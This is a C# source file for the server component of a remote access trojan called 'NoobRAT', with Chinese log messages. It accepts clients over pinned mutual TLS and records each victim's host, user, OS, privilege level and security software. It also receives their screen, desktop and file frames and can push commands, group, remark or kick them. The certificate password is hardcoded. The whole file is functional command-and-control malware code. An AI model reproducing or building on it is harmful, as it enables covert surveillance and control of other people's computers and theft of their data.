using System;
using System.Collections.Generic;
using System.IO;
using System.Net;
using System.Net.Security;
using System.Net.Sockets;
using System.Security.Authentication;
using System.Security.Cryptography.X509Certificates;
using System.Threading;

namespace NoobRAT.Net
{
    public class ServerCore
    {
        private TcpListener _listener;
        private X509Certificate2 _cert;
        private long _idSeq;
        private readonly Queue<long> _freeIds = new Queue<long>();
        private readonly Dictionary<long, OnlineClient> _clients = new Dictionary<long, OnlineClient>();

        private const string CertPassword = "NoobRAT123456NB666";
        private const string PinnedClientThumbprint = "01D9FDDAB1A22225B83423EF34A3AA4816B2280A";

        public event Action<OnlineClient> ClientJoin;
        public event Action<long> ClientLeave;
        public event Action<long, byte[]> FrameReceived;
        public event Action<long, string, byte[]> FileFrame;
        public event Action<string> Log;

        public int Port { get; private set; }
        public bool IsRunning { get; private set; }

        public void Start(int port)
        {
            if (IsRunning) return;
            LoadCert();
            Port = port;
            _listener = new TcpListener(IPAddress.Any, port);
            _listener.Start();
            IsRunning = true;
            Log?.Invoke($"服务端已启动，TLS 监听 0.0.0.0:{port}");

            var accept = new Thread(AcceptLoop) { IsBackground = true };
            accept.Start();
        }

        public void Stop()
        {
            if (!IsRunning) return;
            IsRunning = false;
            try { _listener.Stop(); } catch { }

            lock (_clients)
            {
                foreach (var c in _clients.Values)
                {
                    try { c.Stream?.Close(); } catch { }
                    try { c.Socket.Close(); } catch { }
                }
                _clients.Clear();
                _freeIds.Clear();
            }
            Log?.Invoke($"监听已停止：端口 {Port}");
        }

        private long NextId()
        {
            lock (_clients)
            {
                if (_freeIds.Count > 0) return _freeIds.Dequeue();
                return ++_idSeq;
            }
        }

        private void ReleaseId(long id)
        {
            lock (_clients)
            {
                if (!_freeIds.Contains(id)) _freeIds.Enqueue(id);
            }
        }

        private void AcceptLoop()
        {
            while (IsRunning)
            {
                try
                {
                    TcpClient sock = _listener.AcceptTcpClient();
                    var t = new Thread(() => Handle(sock)) { IsBackground = true };
                    t.Start();
                }
                catch { break; }
            }
        }

        private void Handle(TcpClient sock)
        {
            OnlineClient c = null;
            try
            {
                var ssl = new SslStream(sock.GetStream(), false, ValidateClientCert);
                ssl.AuthenticateAsServer(_cert, true, SslProtocols.Tls12, false);

                sock.ReceiveTimeout = 5000;
                Message.Receive(ssl, out string header, out byte[] _);
                string[] parts = header.Split('|');
                if (parts[0] != "HELLO") { sock.Close(); return; }

                long id = NextId();
                c = new OnlineClient
                {
                    Id = id,
                    Socket = sock,
                    Stream = ssl,
                    Host = parts.Length > 1 ? parts[1] : "?",
                    User = parts.Length > 2 ? parts[2] : "?",
                    Os = parts.Length > 3 ? parts[3] : "?",
                    Pid = parts.Length > 4 ? SafeInt(parts[4]) : 0,
                    Group = parts.Length > 5 ? parts[5] : "",
                    Remark = parts.Length > 6 ? parts[6] : "",
                    Sec = parts.Length > 7 ? parts[7] : "无",
                    Priv = parts.Length > 8 ? parts[8] : "普通",
                    Ip = ((IPEndPoint)sock.Client.RemoteEndPoint).Address.ToString(),
                    OnlineTime = DateTime.Now
                };

                lock (_clients) _clients[id] = c;
                ClientJoin?.Invoke(c);
                Log?.Invoke($"客户端上线：{c.Host} / {c.User} / {c.Ip} / PID {c.Pid}");

                sock.ReceiveTimeout = 0;
                while (sock.Connected)
                {
                    Message.Receive(ssl, out header, out byte[] payload);
                    if (header == "PING") { continue; }
                    if (header.StartsWith("SCREEN|") || header.StartsWith("DESKTOP|")) { FrameReceived?.Invoke(id, payload); continue; }
                    FileFrame?.Invoke(id, header, payload);
                }
            }
            catch (Exception)
            {
                if (c != null)
                {
                    lock (_clients) _clients.Remove(c.Id);
                    ReleaseId(c.Id);
                    ClientLeave?.Invoke(c.Id);
                    Log?.Invoke($"客户端离线：{c.Host}");
                }
                try { c?.Stream?.Close(); } catch { }
                try { sock.Close(); } catch { }
            }
        }

        private void LoadCert()
        {
            var asm = typeof(ServerCore).Assembly;
            string resName = Array.Find(asm.GetManifestResourceNames(), n => n.EndsWith("server.pfx"));
            byte[] pfxBytes;
            using (var rs = asm.GetManifestResourceStream(resName))
            using (var ms = new MemoryStream())
            {
                rs.CopyTo(ms);
                pfxBytes = ms.ToArray();
            }
            _cert = new X509Certificate2(pfxBytes, CertPassword,
                X509KeyStorageFlags.MachineKeySet | X509KeyStorageFlags.Exportable);
        }

        // mTLS：校验客户端出示的证书指纹是否为固定指纹
        private static bool ValidateClientCert(object sender, X509Certificate cert, X509Chain chain, SslPolicyErrors errors)
        {
            if (cert == null) return false;
            using (var x = new X509Certificate2(cert))
            {
                return string.Equals(x.Thumbprint, PinnedClientThumbprint, StringComparison.OrdinalIgnoreCase);
            }
        }

        public void Send(long id, string header) => Send(id, header, null);

        public void Send(long id, string header, byte[] payload)
        {
            lock (_clients)
            {
                if (_clients.TryGetValue(id, out OnlineClient c))
                {
                    try { Message.Send(c.Stream, header, payload); } catch { }
                }
            }
        }

        public void SetGroup(long id, string group)
        {
            string host = null;
            lock (_clients)
            {
                if (!_clients.TryGetValue(id, out OnlineClient c)) return;
                c.Group = group;
                host = c.Host;
                Send(id, "SETGROUP|" + group);
            }
            Log?.Invoke($"分组已更新：{host} -> {group}");
        }

        public void SetRemark(long id, string remark)
        {
            string host = null;
            lock (_clients)
            {
                if (!_clients.TryGetValue(id, out OnlineClient c)) return;
                c.Remark = remark;
                host = c.Host;
                Send(id, "SETREMARK|" + remark);
            }
            Log?.Invoke($"备注已更新：{host} -> {remark}");
        }

        public void Kick(long id)
        {
            lock (_clients)
            {
                if (_clients.TryGetValue(id, out OnlineClient c))
                {
                    try { c.Stream?.Close(); } catch { }
                    try { c.Socket.Close(); } catch { }
                    _clients.Remove(id);
                    ReleaseId(id);
                }
            }
        }

        public IReadOnlyList<OnlineClient> Snapshot()
        {
            lock (_clients) return new List<OnlineClient>(_clients.Values);
        }

        private static int SafeInt(string s)
        {
            int.TryParse(s, out int v);
            return v;
        }
    }
}
